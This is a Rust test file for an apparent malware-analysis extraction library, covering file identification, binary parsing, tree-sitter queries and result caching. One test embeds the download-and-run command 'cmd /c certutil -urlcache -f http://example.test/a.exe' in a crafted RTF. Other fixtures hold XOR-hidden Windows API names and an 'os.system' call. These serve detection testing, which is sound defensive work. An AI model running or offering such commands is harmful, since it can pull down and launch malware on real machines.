use super::*;

#[test]
fn guarded_turns_a_panic_into_its_message() {
    assert_eq!(guarded("test", || 7).ok(), Some(7));
    let caught = guarded::<()>("test", || panic!("boom"));
    assert_eq!(caught.err().map(|panic| panic.0), Some("boom".to_string()));
}

#[test]
fn invalid_utf8_cfml_does_not_take_down_the_caller() {
    // The CFML flow parse runs outside the extraction pipeline, so it needs
    // its own guard: a panic there must not abort the whole process.
    let mut source = b"<cfset a = ".to_vec();
    source.extend(std::iter::repeat_n(0xFF, 100));
    source.extend_from_slice(b".foo()>");
    let parsed = OpenOptions::new()
        .path(Path::new("x.cfm"))
        .file_type(FileType::Cfml)
        .open(&source);
    let _ = parsed.flow();
    let _ = parsed.symbols();
}

#[test]
fn failed_identification_is_recorded_as_an_error() {
    let fileid = FileId {
        source: fileid::DetectionSource::Failed,
        ..FileId::forced(FileType::Unknown)
    };
    let parsed = ParsedFile::new(b"\x00\x01", fileid, None);
    let entry = parsed.errors().iter().next().expect("recorded");
    assert_eq!(entry.stage, Stage::Identify);
    assert_eq!(entry.kind, DiagnosticKind::Panic);
}

#[cfg(unix)]
#[test]
fn non_utf8_basename_is_kept_lossily() {
    use std::os::unix::ffi::OsStrExt;
    let path = Path::new(std::ffi::OsStr::from_bytes(b"dropper-\xff.sh"));
    let parsed = OpenOptions::new().path(path).open(b"#!/bin/sh\necho hi\n");
    assert_eq!(
        parsed
            .values()
            .get("file.basename")
            .and_then(|v| v.as_str()),
        Some("dropper-\u{fffd}.sh")
    );
}

#[test]
fn validate_source_query_accepts_every_parser_language() {
    for language in [
        "javascript",
        "typescript",
        "python",
        "go",
        "rust",
        "java",
        "bash",
        "ruby",
        "lua",
        "csharp",
        "c",
        "cpp",
        "scala",
        "objc",
        "kotlin",
        "swift",
        "powershell",
        "php",
        "perl",
        "groovy",
        "zig",
        "elixir",
        "makefile",
        "clojure",
        "batch",
    ] {
        let file_type = file_type_for_language(language)
            .unwrap_or_else(|| panic!("{language} has a parser but no query mapping"));
        assert!(formats::source::supports(file_type), "{language}");
        validate_source_query(language, "(_) @node").unwrap_or_else(|e| panic!("{language}: {e}"));
    }
}

#[test]
fn validate_source_query_accepts_aliases() {
    for (alias, label) in SOURCE_LANGUAGE_ALIASES {
        assert_eq!(
            file_type_for_language(alias),
            file_type_for_language(label),
            "{alias}"
        );
        validate_source_query(alias, "(_) @node").unwrap_or_else(|e| panic!("{alias}: {e}"));
    }
}

#[test]
fn compiled_source_query_runs_with_its_returned_grammar() {
    use tree_sitter::StreamingIterator;

    let (language, query) = compile_source_query("js", "(identifier) @name").unwrap();
    let source = b"let answer = 42;";
    let mut parser = tree_sitter::Parser::new();
    parser.set_language(&language).unwrap();
    let tree = parser.parse(source, None).unwrap();
    let mut cursor = tree_sitter::QueryCursor::new();
    let mut matches = cursor.matches(&query, tree.root_node(), source.as_slice());
    let capture = matches.next().unwrap().captures()[0];
    assert_eq!(query.capture_names()[capture.index as usize], "name");
    assert_eq!(&source[capture.node.byte_range()], b"answer");
    assert!(matches.next().is_none());
}

#[test]
fn validate_source_query_reports_unsupported_language() {
    let err = validate_source_query("cobol", "(_) @node").unwrap_err();
    assert!(matches!(&err, Error::UnsupportedLanguage(name) if name == "cobol"));
    assert_eq!(err.to_string(), "unsupported language for ast query: cobol");
    assert!(std::error::Error::source(&err).is_none());
}

#[test]
fn read_input_refuses_oversized_and_non_regular_files() {
    let dir = tempfile::tempdir().unwrap();
    let file = dir.path().join("a.bin");
    std::fs::write(&file, b"0123456789").unwrap();
    assert_eq!(read_input(&file, 10).unwrap(), b"0123456789");

    let Err(Error::Io { path, source }) = read_input(&file, 9) else {
        panic!("an input over the cap is refused");
    };
    assert_eq!(source.kind(), std::io::ErrorKind::FileTooLarge);
    assert_eq!(path.as_deref(), Some(file.as_path()));

    #[cfg(unix)]
    {
        let Err(Error::Io { source, .. }) = read_input(dir.path(), 1 << 20) else {
            panic!("a directory is refused");
        };
        assert_eq!(source.kind(), std::io::ErrorKind::InvalidInput);
    }
}

#[test]
fn validate_source_query_reports_invalid_query_with_its_cause() {
    let err = validate_source_query("python", "(no_such_node) @n").unwrap_err();
    let Error::InvalidQuery { language, source } = &err else {
        panic!("expected InvalidQuery, got {err:?}");
    };
    assert_eq!(language, "python");
    assert_eq!(source.kind, tree_sitter::QueryErrorKind::NodeType);
    // The cause is the `source()`, not repeated in the message.
    assert_eq!(err.to_string(), "invalid tree-sitter query for python");
    assert_eq!(
        crate::error::display_chain(&err),
        format!("invalid tree-sitter query for python: {source}")
    );
    let cause = std::error::Error::source(&err).expect("source");
    assert!(cause.downcast_ref::<tree_sitter::QueryError>().is_some());
}

/// The content/extension transition is path-derived but is written into
/// the extraction output, so it has to be part of the disk-cache key.
/// Identical bytes named `x.woff2` and `x.wav` detect as the same type; were
/// the transition not in the key they would share a cache entry, and
/// whichever was scanned first would decide the mismatch metric for both.
#[test]
fn cache_variant_separates_extension_transitions() {
    let as_font =
        extraction_cache_variant(None, FileType::Shell, true, Some(("script", "font")), None);
    let as_unknown = extraction_cache_variant(
        None,
        FileType::Shell,
        true,
        Some(("script", "unknown")),
        None,
    );
    let consistent = extraction_cache_variant(None, FileType::Shell, false, None, None);
    assert_ne!(as_font, as_unknown);
    assert_ne!(as_font, consistent);
    assert_ne!(as_unknown, consistent);
    // Same transition, same bytes, same detected type: still one entry, so
    // a tree full of `.woff2` files does not lose cache sharing.
    assert_eq!(
        as_font,
        extraction_cache_variant(None, FileType::Shell, true, Some(("script", "font")), None)
    );
}

/// A mismatch whose transition could not be named must not collapse onto
/// the no-mismatch key.
#[test]
fn cache_variant_separates_unnamed_mismatch() {
    assert_ne!(
        extraction_cache_variant(None, FileType::Shell, true, None, None),
        extraction_cache_variant(None, FileType::Shell, false, None, None)
    );
}

/// A host's namespace keeps its entries apart from every other namespace,
/// and from hosts that set none.
#[test]
fn cache_variant_separates_host_namespaces() {
    let key = |namespace| extraction_cache_variant(namespace, FileType::Elf, false, None, None);
    assert_ne!(key(Some("a")), key(Some("b")));
    assert_ne!(key(Some("a")), key(None));
    assert_eq!(key(Some("a")), key(Some("a")));
}

#[test]
fn cache_variant_separates_basename_facts() {
    // Identical Rust bytes can be a build hook or an ordinary module.
    // Archive extraction and standalone scans must not inherit whichever
    // basename happened to populate the content cache first.
    let key = |name| extraction_cache_variant(None, FileType::Rust, false, None, name);
    assert_ne!(key(Some("build.rs")), key(Some("lib.rs")));
    assert_ne!(key(Some("build.rs")), key(None));
    assert_ne!(key(Some("")), key(None));
    assert_eq!(key(Some("build.rs")), key(Some("build.rs")));
}

/// `stage_for` derives its source branch from the grammar table; it must
/// still cover every language it listed by hand, JCL included.
#[test]
fn stage_for_tags_every_source_language() {
    for file_type in [
        FileType::JavaScript,
        FileType::TypeScript,
        FileType::Python,
        FileType::Go,
        FileType::Rust,
        FileType::Java,
        FileType::Shell,
        FileType::Php,
        FileType::Ruby,
        FileType::Lua,
        FileType::CSharp,
        FileType::C,
        FileType::Scala,
        FileType::ObjectiveC,
        FileType::Kotlin,
        FileType::Swift,
        FileType::PowerShell,
        FileType::Perl,
        FileType::Groovy,
        FileType::Zig,
        FileType::Elixir,
        FileType::Clojure,
        FileType::Batch,
        FileType::Jcl,
        FileType::Makefile,
    ] {
        assert_eq!(stage_for(file_type), Stage::SourceExtract, "{file_type:?}");
    }
    assert_eq!(stage_for(FileType::Vbs), Stage::FormatExtract);
    assert_eq!(stage_for(FileType::Pe), Stage::PeParse);
}

#[test]
fn open_classifies_text() {
    let bytes = b"hello world\n";
    let parsed = open(bytes);
    assert_eq!(parsed.bytes(), bytes);
}

#[test]
fn parse_count_is_one_after_any_view_access() {
    let bytes = b"{\"name\":\"test\"}";
    let parsed = open(bytes);
    assert_eq!(parsed.parse_count(), 0);
    let _ = parsed.values();
    assert_eq!(parsed.parse_count(), 1);
    let _ = parsed.text();
    let _ = parsed.literals();
    let _ = parsed.metrics();
    assert_eq!(parsed.parse_count(), 1, "subsequent views must not reparse");
}

#[test]
fn chm_overlay_uses_archive_data_and_directory_extents() {
    let (Some(overlay), Some(directory_at_end)) = (
        crate::test_corpus::sample("chm/overlay-persistence-sample.chm.zst"),
        crate::test_corpus::sample("chm/directory-at-end.chm"),
    ) else {
        return;
    };
    let parsed = open(&overlay);
    let metrics = parsed.metrics();
    assert_eq!(metrics.get("binary.has_overlay"), Some(1.0));
    assert_eq!(metrics.get("binary.overlay_size"), Some(1546.0));
    assert!(metrics.get("binary.overlay_entropy").is_some());

    // This CHM stores its directory after the compressed data stream.
    // Its full physical length is archive content, despite looking like
    // a suffix when only section-0 entries are considered.
    let parsed = open(&directory_at_end);
    assert_eq!(parsed.metrics().get("binary.has_overlay"), None);
}

#[test]
fn extraction_cache_separates_path_dependent_file_types() {
    assert_ne!(
        extraction_cache_variant(None, FileType::Gz, false, None, None),
        extraction_cache_variant(None, FileType::Npm, false, None, None),
    );
    assert_eq!(
        extraction_cache_variant(None, FileType::Npm, false, None, None),
        extraction_cache_variant(None, FileType::Npm, false, None, None),
    );
}

#[test]
fn extracted_round_trips_through_cache_json() {
    // The cache stores the extraction snapshot as zstd-compressed
    // JSON, so a real, rich extraction (sections, symbols, the
    // stng-typed byte-scan `text` tier, metrics, identity) must
    // survive serialize -> deserialize -> serialize unchanged.
    // Caching is off by default, so `extracted()` returns a freshly
    // computed extraction to round-trip.
    let bytes = std::fs::read("tests/fixtures/test.exe").expect("test.exe fixture should exist");
    let parsed = open(&bytes);
    let original = parsed.extracted();
    let json = serde_json::to_vec(original).expect("serialize Extracted");
    let restored: Extracted = serde_json::from_slice(&json).expect("deserialize Extracted");
    assert_eq!(
        serde_json::to_value(original).unwrap(),
        serde_json::to_value(&restored).unwrap(),
        "Extracted must round-trip losslessly through the cache JSON form"
    );
    // Confirm the fixture actually exercised the stng-typed text tier
    // (the field that newly gained Deserialize), not just empty views.
    assert!(
        !original.strings.text.is_empty(),
        "fixture should yield byte-scan strings"
    );
}

/// A universal Mach-O's per-slice imports and exports are part of the cached
/// extraction: a cache hit must hand a consumer the other slices too, or it
/// would report only the primary slice's imports on a second scan.
#[test]
fn slice_symbols_round_trip_through_cache_json() {
    let Some(bytes) = crate::test_corpus::sample("macho/lcg_xor_executable_constants.macho.zst")
    else {
        return;
    };
    let parsed = open(&bytes);
    let original = parsed.extracted();
    assert_eq!(original.slice_symbols.others().count(), 1);
    assert!(original.slice_symbols.others().all(|(_, s)| !s.is_empty()));
    let json = serde_json::to_vec(original).expect("serialize Extracted");
    let restored: Extracted = serde_json::from_slice(&json).expect("deserialize Extracted");
    assert_eq!(restored.slice_symbols, original.slice_symbols);
}

#[test]
fn pe_instruction_xor_strings_keep_provenance_across_the_cache() {
    // Synthetic PE containing only a decoder and inert API-name strings.
    // Names recovered from content must not be promoted into PE imports.
    let bytes = include_bytes!("../tests/fixtures/pe-xor-decoder.exe");
    let extracted = OpenOptions::new().open(bytes).run_pipeline();
    let check = |e: &Extracted| {
        let network = e
            .strings
            .text
            .iter()
            .find(|s| s.value == "InternetReadFile")
            .expect("instruction-derived XOR string must reach filefacts text");
        assert_eq!(network.method, stng::StringMethod::XorDecode);
        assert_eq!(
            network.source_spans().collect::<Vec<_>>(),
            vec![(0x800, 16), (0x600, 21)]
        );
        assert!(e.strings.text.iter().any(|s| s.value == "ShellExecuteW"));
        assert!(!e.symbols.iter().any(|s| s.kind() == SymbolKind::Import));
    };
    check(&extracted);
    let json = serde_json::to_vec(&extracted).unwrap();
    let restored: Extracted = serde_json::from_slice(&json).unwrap();
    check(&restored);
}

#[test]
fn cache_keeps_strings_decoded_out_of_the_file() {
    // An RTF's `\objdata` hex decodes to a command that appears nowhere
    // in the file's bytes. Those rows are appended to the text tier and
    // must survive the cache round-trip with the rest.
    let mut blob = Vec::new();
    blob.extend_from_slice(&0x0105_u32.to_le_bytes());
    blob.extend_from_slice(&2u32.to_le_bytes());
    blob.extend_from_slice(&8u32.to_le_bytes());
    blob.extend_from_slice(b"Package\0");
    blob.extend_from_slice(&0u32.to_le_bytes());
    blob.extend_from_slice(&0u32.to_le_bytes());
    let payload = b"cmd /c certutil -urlcache -f http://example.test/a.exe";
    blob.extend_from_slice(&(payload.len() as u32).to_le_bytes());
    blob.extend_from_slice(payload);
    let hex: String = blob.iter().map(|b| format!("{b:02x}")).collect();
    let bytes = format!("{{\\rtf1\\ansi{{\\object\\objemb{{\\*\\objdata {hex}}}}}}}").into_bytes();

    let extracted = open(&bytes).run_pipeline();
    let has_command = |e: &Extracted| e.strings.text.iter().any(|s| s.value.contains("certutil"));
    assert!(has_command(&extracted), "decoded command should be present");

    let json = serde_json::to_vec(&extracted).expect("serialize extraction");
    let rehydrated: Extracted = serde_json::from_slice(&json).unwrap();
    assert!(
        has_command(&rehydrated),
        "decoded command must survive the cache round-trip"
    );
}

#[test]
fn cache_round_trips_text_rows_in_order() {
    // The disk cache stores the byte-scan rows itself, as one list in
    // extraction order, so a cached `open` returns exactly the rows (and
    // order) a fresh one does.
    let bytes = std::fs::read("tests/fixtures/test.exe").expect("test.exe fixture should exist");
    let extracted = open(&bytes).run_pipeline();
    let want: Vec<stng::ExtractedString> = extracted.strings.text.rows().to_vec();
    assert!(!want.is_empty(), "fixture should yield byte-scan strings");

    let json = serde_json::to_vec(&extracted).expect("serialize extraction");
    let got: Extracted = serde_json::from_slice(&json).expect("deserialize");
    assert_eq!(
        got.strings.text.rows().to_vec(),
        want,
        "cached text rows must match the fresh extraction exactly"
    );
}

#[test]
fn metrics_always_include_size_and_entropy() {
    let bytes = b"x".repeat(256);
    let parsed = open(&bytes);
    let m = parsed.metrics();
    assert_eq!(m.get("file.size"), Some(256.0));
    assert!(m.get("file.entropy").unwrap() < 0.01);
}

/// A healthy PE fixture should produce zero parse errors and
/// no `parse.error_count` metric — the typed Errors view stays
/// empty.
#[test]
fn healthy_pe_emits_no_parse_errors() {
    let bytes = std::fs::read("tests/fixtures/test.exe").expect("test.exe fixture should exist");
    let parsed = open(&bytes);
    // Realize.
    let _ = parsed.values();
    assert!(parsed.errors().is_empty());
    assert!(parsed.metrics().get("parse.error_count").is_none());
}

/// Malformed ELF bytes (anything that starts \x7fELF but is
/// otherwise truncated) trip goblin's parse. The error must
/// land in the typed Errors view tagged `elf-parse` and the
/// generic byte-level metrics (file.size, file.entropy)
/// must still be present — partial data is the contract.
#[test]
fn malformed_elf_records_error_but_keeps_byte_metrics() {
    // ELF magic + half a header — enough to be classified as
    // ELF by fileid, not enough for goblin to parse.
    let mut bytes = Vec::from(b"\x7fELF" as &[u8]);
    bytes.extend_from_slice(&[2, 1, 1, 0, 0, 0, 0, 0, 0, 0, 0, 0]);
    let parsed = open(&bytes);
    let _ = parsed.values();

    // Byte-level metrics survive even though the format parse
    // failed — generic::extract ran before format dispatch.
    assert!(parsed.metrics().get("file.size").is_some());

    // Structured error recorded.
    let errors = parsed.errors();
    assert!(!errors.is_empty(), "expected a malformed-elf error entry");
    let entry = errors.iter().next().unwrap();
    assert_eq!(entry.kind, DiagnosticKind::Malformed);
    assert_eq!(entry.stage, Stage::ElfParse);

    // Aggregate count metric.
    assert!(parsed.metrics().get("parse.error_count").is_some());
    // Specific format metric.
    assert!(parsed.metrics().get("elf.parse_failed").is_some());
}

/// A file cut off before its trailing section header table still has an
/// intact ELF header and program headers; those must be parsed rather
/// than the whole binary reported as unparseable.
#[test]
fn truncated_elf_section_table_keeps_segment_view() {
    let full = include_bytes!("../tests/fixtures/test.elf");
    let shoff = usize::try_from(u64::from_le_bytes(full[0x28..0x30].try_into().unwrap())).unwrap();
    let parsed = open(&full[..shoff + 64]);
    let _ = parsed.values();
    assert!(parsed.metrics().get("elf.parse_failed").is_none());
    assert!(
        parsed
            .metrics()
            .get("elf.section_headers_truncated")
            .is_some()
    );
    assert!(parsed.metrics().get("elf.program_header_count").is_some());
}

#[test]
fn guarded_tree_sitter_skip_records_source_error_and_metric() {
    // Python's scanner state is modeled, and indentation this deep would
    // overflow its serialization buffer, so tree-sitter is never invoked.
    // The skip should be visible to callers instead of silently looking
    // like a source file with no AST.
    let mut source = String::new();
    for depth in 0..600 {
        source.push_str(&" ".repeat(depth));
        source.push_str("if x:\n");
    }
    source.push_str(&" ".repeat(600));
    source.push_str("pass\n");
    let parsed = OpenOptions::new()
        .path(std::path::Path::new("deep.py"))
        .open(source.as_bytes());
    let metrics = parsed.metrics();

    assert_eq!(parsed.fileid().file_type(), FileType::Python);
    assert!(metrics.get("file.size").is_some());
    assert_eq!(metrics.get("source.ast_unavailable"), Some(1.0));
    assert_eq!(
        metrics.get("source.ast_unavailable.tree_sitter_guard"),
        Some(1.0)
    );
    assert!(metrics.get("ast.node_count").is_none());

    let errors = parsed.errors();
    assert_eq!(errors.len(), 1);
    let entry = errors.iter().next().unwrap();
    assert_eq!(entry.kind, DiagnosticKind::Fallback);
    assert_eq!(entry.stage, Stage::SourceParse);
    assert!(entry.message.contains("tree-sitter parse skipped"));
    assert_eq!(metrics.get("parse.error_count"), Some(1.0));
}

/// Bytes no other test (or earlier run) has cached.
fn unique_script(tag: &str) -> Vec<u8> {
    let ns = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map_or(0, |d| d.as_nanos());
    format!("#!/bin/sh\necho {tag} {} {ns}\n", std::process::id()).into_bytes()
}

/// Each `ParsedFile` reads and writes the disk cache only as its own
/// options say, whatever another file opened alongside asked for.
#[test]
fn cache_setting_belongs_to_each_parsed_file() {
    let bytes = unique_script("cache-setting");
    let dir = tempfile::tempdir().unwrap();
    let cached = OpenOptions::new().cache(true).cache_dir(dir.path());

    let first = cached.open(&bytes);
    let _ = first.metrics();
    assert_eq!(first.parse_count(), 1, "nothing cached yet");

    let uncached = OpenOptions::new().cache(false).open(&bytes);
    let _ = uncached.metrics();
    assert_eq!(uncached.parse_count(), 1, "cache off: must not read it");

    let second = cached.open(&bytes);
    let _ = second.metrics();
    assert_eq!(second.parse_count(), 0, "cache on: served the entry");
    assert_eq!(
        serde_json::to_value(second.values()).unwrap(),
        serde_json::to_value(first.values()).unwrap()
    );
}

/// The cache key starts with the recovery fingerprint and changes with every
/// keyed input that changes a persisted extraction — the detected type, a
/// content/extension mismatch, the host namespace, the basename.
#[test]
fn cache_key_tracks_every_output_affecting_input() {
    let key = |file_type, mismatch, basename| {
        extraction_cache_variant(None, file_type, mismatch, None, basename)
    };
    assert!(key(FileType::Elf, false, None).starts_with(RECOVERY_FINGERPRINT));

    let distinct: std::collections::HashSet<String> = [
        key(FileType::Elf, false, None),
        key(FileType::Pe, false, None),
        key(FileType::Elf, true, None),
        key(FileType::Elf, false, Some("a.out")),
        extraction_cache_variant(Some("ns"), FileType::Elf, false, None, None),
    ]
    .into_iter()
    .collect();
    assert_eq!(
        distinct.len(),
        5,
        "every keyed input is distinct: {distinct:?}"
    );
}

/// A raised cancellation flag abandons the source parse of the file it
/// was given to, leaving the other views intact; an unraised one, or
/// none, changes nothing.
#[test]
fn cancellation_flag_reaches_the_source_parse() {
    let source = "def f():\n    return 1\n".repeat(20_000);
    let path = Path::new("cancel.py");

    let raised = AtomicBool::new(true);
    let cancelled = OpenOptions::new()
        .path(path)
        .cancellation(&raised)
        .open(source.as_bytes());
    assert!(cancelled.source_ast().is_none());
    let metrics = cancelled.metrics();
    assert_eq!(
        metrics.get("source.ast_unavailable.parse_cancelled"),
        Some(1.0)
    );
    assert_eq!(metrics.get("file.size"), Some(source.len() as f64));

    let lowered = AtomicBool::new(false);
    let options = OpenOptions::new().path(path).cancellation(&lowered);
    assert!(options.open(source.as_bytes()).source_ast().is_some());
    // The flag belongs to the options that carried it, not the process.
    let plain = OpenOptions::new().path(path).open(source.as_bytes());
    assert!(plain.source_ast().is_some());
}

#[test]
fn open_options_identify_by_path_forced_type_or_precomputed_fileid() {
    let bytes = b"{\"name\":\"x\",\"version\":\"1.0.0\"}";
    let path = Path::new("package.json");
    let by_path = OpenOptions::new().path(path).open(bytes);
    assert_eq!(by_path.fileid().file_type(), FileType::PackageJson);
    assert_ne!(open(bytes).fileid().file_type(), FileType::PackageJson);

    // A forced type still takes the path's basename.
    let forced = OpenOptions::new()
        .path(path)
        .file_type(FileType::Text)
        .open(bytes);
    assert_eq!(forced.fileid().file_type(), FileType::Text);
    assert_eq!(
        forced
            .values()
            .get("file.basename")
            .and_then(|v| v.as_str()),
        Some("package.json")
    );

    let fileid = FileId::from_path_and_bytes(path, bytes);
    let precomputed = OpenOptions::new()
        .file_type(FileType::Text)
        .fileid(fileid)
        .open(bytes);
    assert_eq!(precomputed.fileid().file_type(), FileType::PackageJson);
}

/// A source query stopped by its time budget is returned but not cached. The
/// work budget and the wall-clock backstop share that limit, and the backstop
/// stops at a point that depends on load, so the facts of a run on a busy
/// machine must not stand in for every later open of the same bytes. A match
/// or output limit follows from the bytes alone and is cached as usual.
#[test]
fn source_query_timeout_is_not_cached() {
    let fresh = || open(b"import os\nos.system('id')\n").run_pipeline();
    let limited = |which| {
        let mut extracted = fresh();
        extracted
            .metrics
            .insert(source_query_limited("imports", which), 1.0);
        cache_outcome(extracted, false)
    };
    assert!(matches!(
        limited(QueryLimit::Timeout),
        cache::Computed::Transient(_)
    ));
    assert!(matches!(
        limited(QueryLimit::Match),
        cache::Computed::Cacheable(_)
    ));
    assert!(matches!(
        limited(QueryLimit::Output),
        cache::Computed::Cacheable(_)
    ));
    assert!(matches!(
        cache_outcome(fresh(), false),
        cache::Computed::Cacheable(_)
    ));
    assert!(matches!(
        cache_outcome(fresh(), true),
        cache::Computed::Transient(_)
    ));
}

#[test]
fn archive_text_is_optional_and_cached_separately() {
    use std::io::{Cursor, Write};
    let mut zip = zip::ZipWriter::new(Cursor::new(Vec::new()));
    let stored =
        zip::write::SimpleFileOptions::default().compression_method(zip::CompressionMethod::Stored);
    zip.start_file("message.txt", stored).unwrap();
    zip.write_all(b"printable message inside the archive")
        .unwrap();
    let bytes = zip.finish().unwrap().into_inner();
    let dir = tempfile::tempdir().unwrap();
    let options = OpenOptions::new().cache(true).cache_dir(dir.path());
    let full = options.open(&bytes);
    assert!(!full.text().is_empty());
    let metadata = options.clone().archive_text(false).open(&bytes);
    assert!(metadata.text().is_empty());
    assert_eq!(metadata.archive_members()[0].path, "message.txt");
    assert_eq!(
        metadata.archive_members().len(),
        full.archive_members().len()
    );
    assert!(!options.open(&bytes).text().is_empty());
    let text = b"#!/bin/sh\necho ordinary source code\n";
    assert!(!options.archive_text(false).open(text).text().is_empty());
}
